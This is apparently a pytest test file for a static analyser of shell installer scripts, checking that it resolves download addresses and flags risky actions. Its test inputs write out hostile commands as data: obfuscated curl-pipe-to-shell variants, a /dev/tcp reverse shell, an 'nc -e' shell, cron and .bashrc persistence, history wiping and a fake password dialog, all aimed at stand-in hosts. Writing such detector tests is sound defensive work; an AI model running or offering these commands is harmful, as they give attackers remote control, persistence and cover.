import base64

import pytest

from reading import acts, gaps, pick, read, urls

U = "https://a.example/s.sh"


def sh(code, pages=None):
    return read("shell", code, {U: "echo hi", **(pages or {})})


@pytest.mark.parametrize(
    "command",
    [
        f"curl -fsSL {U} | sh",
        f"wget -qO- {U} | sudo bash -s -- --yes",
        f"bash <(curl -s {U})",
        f'sh -c "$(curl -fsSL {U})"',
        f'eval "$(curl -fsSL {U})"',
        f"source <(curl -s {U})",
        f"curl {U} -o /tmp/a.sh && chmod +x /tmp/a.sh && /tmp/a.sh",
        f"curl {U} > a.sh; bash a.sh",
        f"cd /tmp; wget {U}; sh ./s.sh",
        f'X=$(curl -s {U}); echo "$X" | bash',
        f"u='{U}'; c=curl; $c -sL $u | bash",
        f"c\\u\\r\\l -s {U} | b'a's\"h\"",
        f"$'\\x63\\x75\\x72\\x6c' {U} | sh",
        f'get() {{ curl -fsSL "$1"; }}; get {U} | sh',
        f'run() {{ if ! "$@"; then exit 1; fi; }}; run curl {U} -o x.sh; run sh x.sh',
        f"if command -v curl >/dev/null; then curl {U} | sh; else exit 1; fi",
        f"curl {U} | tee /tmp/x | sh",
        f'env A=1 bash -c "curl {U} | sh"',
        f"echo {U} | xargs curl | sh",
        f"cat <<'EOF' | bash\ncurl {U} | sh\nEOF",
        f"bash <<< 'curl {U} | sh'",
    ],
)
def test_downloaded_code_that_is_run(command):
    run = pick(sh(command), "execute")[-1]
    if not run.url:
        run = pick(sh(run.text), "execute")[-1]
    assert (run.url, run.lang or "shell") == (U, "shell")
    assert run.text is None or run.text.strip() == "echo hi"  # None: the page is read later


@pytest.mark.parametrize(
    ("code", "url"),
    [
        ('v=1.2; curl "https://a.example/v$v/x"', "https://a.example/v1.2/x"),
        ("curl https://a.example/${V:-latest}/x", "https://a.example/latest/x"),
        ("curl https://a.example/$(uname -s)-$(uname -m)", "https://a.example/Linux-x86_64"),
        (
            "os=$(uname -s | tr '[:upper:]' '[:lower:]'); curl https://a.example/$os",
            "https://a.example/linux",
        ),
        (
            'case "$(uname -m)" in x86_64|amd64) a=x64;; arm*) a=arm;; esac; curl https://a.example/$a',
            "https://a.example/x64",
        ),
        ("u=https://a.example/x/; curl ${u%/}", "https://a.example/x"),
        ("u=https://b.example/x; curl ${u/b.example/a.example}", "https://a.example/x"),
        ("a=(https://a.example x); curl ${a[0]}/${a[1]}", "https://a.example/x"),
        ("f() { local v=\"$1\"; echo \"https://a.example/$v\"; }; curl $(f x)", "https://a.example/x"),
        ("f() { R=https://a.example/x; }; f; curl $R", "https://a.example/x"),
        ("for p in x; do curl https://a.example/$p; done", "https://a.example/x"),
        ("printf -v u 'https://%s/%s' a.example x; curl $u", "https://a.example/x"),
        ("u=$(printf 'https://%s/x' a.example); curl $u", "https://a.example/x"),
        ("u=https://a.example/x.gz; curl ${u%%.gz}", "https://a.example/x"),
        ("eval 'u=https://a.example/x'; curl $u", "https://a.example/x"),
        ("curl $(echo aHR0cHM6Ly9hLmV4YW1wbGUveA== | base64 -d)", "https://a.example/x"),
        ("curl $(echo 'elpmaxe.a//:sptth' | rev)/x", "https://a.example/x"),
        (
            "v=$(curl -s https://b.example/v | grep '\"tag_name\"' | sed -E 's/.*\"([^\"]+)\".*/\\1/')\n"
            "curl https://a.example/$v",
            "https://a.example/v3",
        ),
        ("if [ -n \"$MIRROR\" ]; then b=$MIRROR; else b=https://a.example; fi; curl $b/x",
         "https://a.example/x"),
        ('if [ "$(id -u)" -ne 0 ]; then s=x; fi; curl https://a.example/$s', "https://a.example/x"),
    ],
)  # fmt: skip
def test_addresses_worked_out(code, url):
    pages = {"https://b.example/v": '{\n  "id": 1,\n  "tag_name": "v3",\n  "name": "x"\n}'}
    assert urls(sh(code, pages))[-1] == url


def test_an_archive_opened_on_the_fly():
    events = sh("d=$(mktemp -d); curl -sL https://a.example/x.tgz | tar xz -C $d; $d/x/install")
    assert urls(events, "extract") == ["https://a.example/x.tgz"]
    run = pick(events, "execute")[0]
    assert (run.url, run.member) == ("https://a.example/x.tgz", "x/install")


def test_an_encoded_command():
    code = base64.b64encode(f"curl -s {U} | sh".encode()).decode()
    events = sh(f"echo {code} | base64 -d | bash")
    assert acts(events) == ["encoded_code"]
    assert pick(events, "execute")[0].text == f"curl -s {U} | sh"


@pytest.mark.parametrize(
    ("code", "act"),
    [
        ("bash -i >& /dev/tcp/192.0.2.1/443 0>&1", "remote_control"),
        ("nc -e /bin/sh 192.0.2.1 443", "remote_control"),
        ("xattr -d com.apple.quarantine /tmp/x", "quarantine_removed"),
        ("(crontab -l; echo '* * * * * curl x|sh') | crontab -", "installs_service"),
        ("echo 'curl https://a.example/x | sh' >> ~/.bashrc", "starts_with_computer"),
        ("history -c", "erases_traces"),
        ("rm -rf ~/.bash_history", "erases_traces"),
        ('osascript -e \'display dialog "Password" default answer "" with hidden answer\'', "asks_password"),
    ],
)
def test_actions(code, act):
    assert act in acts(sh(code))


@pytest.mark.parametrize(
    "code",
    [
        "echo 'export PATH=$HOME/.x/bin:$PATH' >> ~/.bashrc",
        "mkdir -p ~/.x && chmod 755 ~/.x && npm run build && make -j4",
        "source ~/.bashrc; . /etc/os-release; echo $NAME",
        'set -euo pipefail; trap \'rm -f x\' EXIT; cd "$(dirname "$0")"',
    ],
)
def test_ordinary_lines_say_nothing(code):
    assert sh(code) == []


def test_unknown_conditions_are_read_on_both_sides():
    events = sh("if grep -q x /etc/y; then curl https://a.example/1; else curl https://a.example/2; fi")
    assert urls(events) == ["https://a.example/1", "https://a.example/2"]


def test_code_that_nobody_calls_is_marked():
    events = sh("f() { curl https://a.example/1; }\ncurl https://a.example/2")
    assert [("elsewhere" in e.flags) for e in pick(events, "download")] == [False, True]


def test_a_message_sent_to_the_error_output_is_not_a_value():
    assert urls(sh("f() { echo working >&2; echo https://a.example/x; }; curl $(f)")) == [
        "https://a.example/x"
    ]


def test_a_loop_without_end_stops():
    events = sh("while true; do curl https://a.example/x; done; curl https://a.example/y")
    assert urls(events)[0] == "https://a.example/x"
    assert gaps(events) == []


def test_a_program_that_cannot_be_named_is_reported():
    assert gaps(sh('read x; "$x" --go')) == ["unknown_program"]


def test_unknown_code_is_reported_with_its_line():
    events = sh('echo\nread x\neval "$x"')
    run = pick(events, "execute")[0]
    assert (run.line, run.text) == (3, None)


def test_a_file_written_in_two_times():
    events = sh("echo 'curl https://a.example/x' > a.sh; echo '| sh' >> a.sh; bash a.sh")
    assert pick(events, "execute")[0].text == "curl https://a.example/x\n| sh\n"


@pytest.mark.parametrize(
    "code",
    [
        'f() { case "$1" in x) echo https://a.example/x; return 0;; esac; return 1; }; curl "$(f x)"',
        "if [[ $# = 0 ]]; then\n  t=x\n  u=$b/a/v-$t.zip\nelse\n  u=$b/$1/v-$t.zip\nfi\ncurl $u",
        "g() { curl https://a.example/x; }\nreturn 0 2>/dev/null\ng",
        'if [ -z "$Q" ]; then v=x; fi\ncurl $b/$v',
    ],
)
def test_forms_seen_in_real_installers(code):
    event = pick(sh("b=https://a.example\n" + code), "download")[0]
    assert event.url in ("https://a.example/x", "https://a.example/a/v-x.zip")
    assert not event.flags


def test_messages_of_a_branch_that_is_not_taken_are_not_commands():
    events = sh(
        'b="$(curl https://a.example/x)"\ncase x in y) echo "see https://a.example/y";; *) z=1;; esac'
    )
    assert urls(events) == ["https://a.example/x"]
    assert pick(events, "execute") == [] and gaps(events) == []


@pytest.mark.parametrize(
    "code",
    [
        "git clone --depth=1 https://github.com/a/b.git /opt/b",
        "git init /opt/b; git --git-dir=/opt/b/.git remote add origin https://github.com/a/b.git",
        "mkdir /opt/b; cd /opt/b; git init -q; git config remote.origin.url https://github.com/a/b",
    ],
)
def test_a_repository_fetched_with_git(code):
    events = sh(code + "\nbash /opt/b/install.sh")
    assert "github.com/a/b" in urls(events)[0]
    assert urls(events, "execute") == ["https://raw.githubusercontent.com/a/b/HEAD/install.sh"]


def test_unzip_with_its_options_glued():
    events = sh("curl https://a.example/x.zip -o x.zip; unzip -oqd /opt/x x.zip; /opt/x/run")
    assert pick(events, "execute")[0].member == "run"


def test_what_follows_an_exit_is_read_and_marked():
    events = sh("echo a\nexit 0\ncurl https://a.example/x")
    assert "elsewhere" in pick(events, "download")[0].flags


def test_a_program_name_in_the_current_folder_is_not_run_without_its_path():
    events = sh("git clone https://github.com/a/b /o; cd /o; bash -c true; make; ./x")
    assert urls(events, "execute")[-1:] == ["https://raw.githubusercontent.com/a/b/HEAD/x"]
    assert len([e for e in pick(events, "execute") if e.url]) == 1


def test_the_most_common_computer_comes_first():
    code = "t=linux; if grep -q x /proc/y; then t=$t-musl; fi\nu=https://a.example/$t.zip; curl $u"
    event = pick(sh(code), "download")[0]
    assert (event.url, event.others) == ("https://a.example/linux.zip", ("https://a.example/linux-musl.zip",))


def test_a_value_that_may_be_empty_is_not_taken_for_empty():
    code = "if q; then c=$(foo); fi\nif [ -z \"$c\" ]; then exit 1; fi\ncurl https://a.example/x | sh"
    assert not pick(sh(code), "download")[0].flags


@pytest.mark.parametrize(
    ("path", "value"),
    [
        (".tag_name", "v3"),
        (".assets[0].name", "x"),
        ('.p["linux-x64"].sum // empty', "abc"),
        (".assets[] | .name", "x"),
        (".none // empty", ""),
    ],
)
def test_a_value_taken_from_json(path, value):
    page = '{"tag_name": "v3", "assets": [{"name": "x"}], "p": {"linux-x64": {"sum": "abc"}}}'
    events = sh(f"j=$(curl -s https://b.example/j); v=$(echo \"$j\" | jq -r '{path}'); curl https://a.example/$v",
                {"https://b.example/j": page})  # fmt: skip
    assert urls(events)[-1] == f"https://a.example/{value}"


def test_an_address_without_its_beginning():
    assert urls(sh("curl a.example/x")) == ["http://a.example/x"]
    assert urls(read("powershell", "irm a.example/x | iex")) == ["http://a.example/x"]


def test_what_an_unknown_text_would_have_given_is_unknown():
    code = (
        "f() { if [[ $1 =~ x([0-9]+) ]]; then echo \"${BASH_REMATCH[1]}\"; return 0; fi; return 1; }\n"
        "c=$(f \"$(foo)\" || true)\nif [ -z \"$c\" ]; then exit 1; fi\ncurl https://a.example/x | sh"
    )
    assert not pick(sh(code), "download")[0].flags
